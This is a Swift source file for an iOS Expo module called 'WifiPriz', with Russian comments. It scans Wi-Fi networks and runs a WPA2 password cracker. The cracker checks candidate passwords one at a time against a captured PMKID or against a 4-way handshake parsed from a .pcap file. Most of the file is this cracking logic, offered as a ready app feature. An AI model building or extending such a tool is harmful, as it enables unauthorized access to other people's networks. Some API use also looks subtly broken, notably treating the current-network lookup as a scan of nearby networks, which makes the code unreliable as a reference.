import ExpoModulesCore
import Foundation
import Network
import SystemConfiguration.CaptiveNetwork
import CoreLocation
import UIKit

/// Модуль WiFi Priz:
///   - сканирование ближайших сетей (NEHotspotNetwork)
///   - текущая сеть (CNCopyCurrentNetworkInfo)
///   - перебор паролей WPA2 «один кандидат за раз»: PMKID-режим и 4-way handshake (.pcap)
///   - вспомогательное: буфер обмена, импорт .pcap
public class WifiPrizModule: Module {

    private var locationHelper: LocationHelper?
    private var pickerDelegate: PcapPicker?
    private var sessions: [String: CrackSession] = [:]
    private var handshakeCache: [String: PcapParser.Handshake] = [:]

    public func definition() -> ModuleDefinition {
        Name("WifiPriz")

        // MARK: Сканирование

        AsyncFunction("getNearbyNetworksAsync") { () async throws -> [[String: Any]] in
            try await self.ensureLocationPermission()
            let networks = await NEHotspotNetwork.fetchCurrentAsync()
            return networks.map { net in
                var dict: [String: Any] = [
                    "ssid": net.ssid ?? "(скрытая сеть)",
                    "rssi": Double(net.signalStrength),
                    "secure": net.isSecure
                ]
                if let bssid = net.bssid { dict["bssid"] = bssid }
                return dict
            }
        }

        AsyncFunction("getCurrentNetworkAsync") { () -> [String: Any]? in
            guard let info = CNCopyCurrentNetworkInfo() as? [String: Any] else { return nil }
            var dict: [String: Any] = [:]
            if let ssid = info[kCNNetworkInfoKeySSID as String] as? String { dict["ssid"] = ssid }
            if let bssid = info[kCNNetworkInfoKeyBSSID as String] as? String { dict["bssid"] = bssid }
            dict["rssi"] = (info[kCNNetworkInfoKeyRSSI as String] as? NSNumber)?.doubleValue ?? -999
            return dict
        }

        AsyncFunction("copyToClipboardAsync") { (text: String) -> Bool in
            UIPasteboard.general.string = text
            return true
        }.runOnQueue(.main)

        // MARK: Сессии перебора

        /// Создаёт сессию проверки кандидатов «один за раз».
        /// mode: "pmkid" | "pcap"
        AsyncFunction("createSessionAsync") { (mode: String, ssid: String, pmkidHex: String, bssidHex: String, filePath: String, candidates: [String]) async throws -> [String: Any] in
            let verifier: (String) -> Bool
            var meta: [String: Any] = [:]

            if mode == "pmkid" {
                guard let pmkid = Data.fromHex(pmkidHex), pmkid.count == 16 else {
                    throw Exception("PMKID должен быть 16 байт в hex (32 символа)")
                }
                let bssid = Data.fromHex(bssidHex) ?? Data(repeating: 0, count: 6)
                verifier = { candidate in
                    WpaCrypto.checkPMKID(password: candidate, ssid: ssid, pmkid: pmkid, bssid: bssid)
                }
                meta["ssid"] = ssid
                meta["bssid"] = bssid.macString
            } else if mode == "pcap" {
                let url = URL(fileURLWithPath: filePath)
                guard FileManager.default.fileExists(atPath: url.path) else {
                    throw Exception("Файл не найден: \(filePath)")
                }
                let handshake: PcapParser.Handshake
                if let cached = self.handshakeCache[filePath] {
                    handshake = cached
                } else {
                    guard let parsed = PcapParser.extractHandshake(fileURL: url) else {
                        throw Exception("В pcap не найден 4-way handshake (нужны EAPOL-кадры M1 и M2)")
                    }
                    self.handshakeCache[filePath] = parsed
                    handshake = parsed
                }
                let targetSSID = ssid.isEmpty ? handshake.ssid : ssid
                let aa = handshake.apMac
                let spa = handshake.staMac
                verifier = { candidate in
                    guard let pmk = WpaCrypto.pmk(password: candidate, ssid: targetSSID) else { return false }
                    let ptk = WpaCrypto.ptk(pmk: pmk, aa: aa, spa: spa,
                                           anonce: handshake.anonce, snonce: handshake.snonce)
                    return WpaCrypto.checkMIC(ptk: ptk, eapolFrame: handshake.rawM2, micFromFrame: handshake.mic)
                }
                meta["ssid"] = targetSSID
                meta["apMac"] = aa.macString
                meta["staMac"] = spa.macString
            } else {
                throw Exception("Неизвестный режим: \(mode)")
            }

            let session = CrackSession(candidates: candidates, verifier: verifier)
            self.sessions[session.id] = session
            var out: [String: Any] = ["sessionId": session.id, "total": candidates.count]
            for (key, value) in meta { out[key] = value }
            return out
        }

        /// Проверяет ровно одного следующего кандидата. Вызывается циклом из JS —
        /// так «окошко» успевает показать каждый вариант.
        AsyncFunction("stepSessionAsync") { (sessionId: String) async throws -> [String: Any] in
            guard let session = self.sessions[sessionId] else {
                throw Exception("Сессия не найдена")
            }
            return try await withCheckedThrowingContinuation { (continuation: CheckedContinuation<[String: Any], Error>) in
                DispatchQueue.global(qos: .userInitiated).async {
                    let result = session.step()
                    continuation.resume(returning: result)
                }
            }
        }

        AsyncFunction("cancelSessionAsync") { (sessionId: String) -> Bool in
            self.sessions.removeValue(forKey: sessionId)
            return true
        }

        // MARK: Разбор pcap

        AsyncFunction("inspectPcapAsync") { (filePath: String) -> [String: Any]? in
            let url = URL(fileURLWithPath: filePath)
            guard let hs = PcapParser.extractHandshake(fileURL: url) else { return nil }
            return [
                "apMac": hs.apMac.macString,
                "staMac": hs.staMac.macString,
                "anonce": hs.anonce.map { $0.map { String(format: "%02x", $0) }.joined() } ?? "",
                "snonce": hs.snonce.map { $0.map { String(format: "%02x", $0) }.joined() } ?? "",
                "mic": hs.mic.map { $0.map { String(format: "%02x", $0) }.joined() } ?? "",
                "descriptorType": Int(hs.descriptorType)
            ]
        }

        AsyncFunction("pickPcapAsync") { () async throws -> String? in
            try await withCheckedThrowingContinuation { (continuation: CheckedContinuation<String?, Error>) in
                DispatchQueue.main.async {
                    let delegate = PcapPicker { url in
                        continuation.resume(returning: url?.path)
                    }
                    self.pickerDelegate = delegate
                    let picker = UIDocumentPickerViewController(forOpeningContentTypes: [.data], asCopy: true)
                    picker.delegate = delegate
                    picker.allowsMultipleSelection = false
                    guard let root = Self.topViewController() else {
                        continuation.resume(throwing: Exception("Нет активного окна"))
                        return
                    }
                    root.present(picker, animated: true)
                }
            }
        }
    }

    // MARK: - Сессия перебора

    private final class CrackSession: @unchecked Sendable {
        let id = UUID().uuidString
        private let candidates: [String]
        private let verifier: (String) -> Bool
        private var index = 0
        private var tested = 0
        private var foundPassword: String? = nil
        private var cancelled = false

        init(candidates: [String], verifier: @escaping (String) -> Bool) {
            self.candidates = candidates
            self.verifier = verifier
        }

        /// Проверяет одного кандидата.
        func step() -> [String: Any] {
            guard !cancelled, index < candidates.count else {
                return ["done": true, "found": foundPassword as Any, "tested": tested, "index": index]
            }
            let candidate = candidates[index]
            index += 1
            let hit = verifier(candidate)
            if hit {
                foundPassword = candidate
                cancelled = true
            } else {
                tested += 1
            }
            return [
                "done": false,
                "candidate": candidate,
                "found": foundPassword as Any,
                "tested": tested,
                "index": index
            ]
        }
    }

    // MARK: - Геолокация

    private func ensureLocationPermission() async throws {
        let status = CLLocationManager.authorizationStatus()
        switch status {
        case .authorizedAlways, .authorizedWhenInUse:
            return
        case .denied, .restricted:
            throw Exception("Нужен доступ к геопозиции: Настройки → Конфиденциальность → Геолокация")
        default:
            try await withCheckedThrowingContinuation { (continuation: CheckedContinuation<Void, Error>) in
                let helper = LocationHelper { granted in
                    if granted {
                        continuation.resume()
                    } else {
                        continuation.resume(throwing: Exception("Доступ к геопозиции не выдан — без него iOS не покажет сети рядом"))
                    }
                }
                self.locationHelper = helper
                helper.start()
            }
        }
    }

    private static func topViewController() -> UIViewController? {
        let scenes = UIApplication.shared.connectedScenes
            .compactMap { $0 as? UIWindowScene }
        let window = scenes.flatMap { $0.windows }.first { $0.isKeyWindow } ?? scenes.flatMap { $0.windows }.first
        var top = window?.rootViewController
        while let presented = top?.presentedViewController { top = presented }
        return top
    }
}

// MARK: - Хелпер геолокации

private final class LocationHelper: NSObject, CLLocationManagerDelegate, @unchecked Sendable {
    private let completion: (Bool) -> Void
    private let manager = CLLocationManager()

    init(completion: @escaping (Bool) -> Void) {
        self.completion = completion
        super.init()
        manager.delegate = self
    }

    func start() {
        manager.requestWhenInUseAuthorization()
    }

    func locationManagerDidChangeAuthorization(_ manager: CLLocationManager) {
        let status = manager.authorizationStatus
        if status == .authorizedAlways || status == .authorizedWhenInUse {
            completion(true)
        } else if status == .denied || status == .restricted {
            completion(false)
        }
    }
}

// MARK: - Выбор .pcap файла

private final class PcapPicker: NSObject, UIDocumentPickerDelegate, @unchecked Sendable {
    private let completion: (URL?) -> Void

    init(completion: @escaping (URL?) -> Void) {
        self.completion = completion
        super.init()
    }

    func documentPicker(_ controller: UIDocumentPickerViewController, didPickDocumentsAt urls: [URL]) {
        completion(urls.first)
    }

    func documentPickerWasCancelled(_ controller: UIDocumentPickerViewController) {
        completion(nil)
    }
}

// MARK: - Асинхронная обёртка NEHotspotNetwork

extension NEHotspotNetwork {
    static func fetchCurrentAsync() async -> [NEHotspotNetwork] {
        await withCheckedContinuation { continuation in
            NEHotspotNetwork.fetchCurrent { networks in
                continuation.resume(returning: networks ?? [])
            }
        }
    }
}
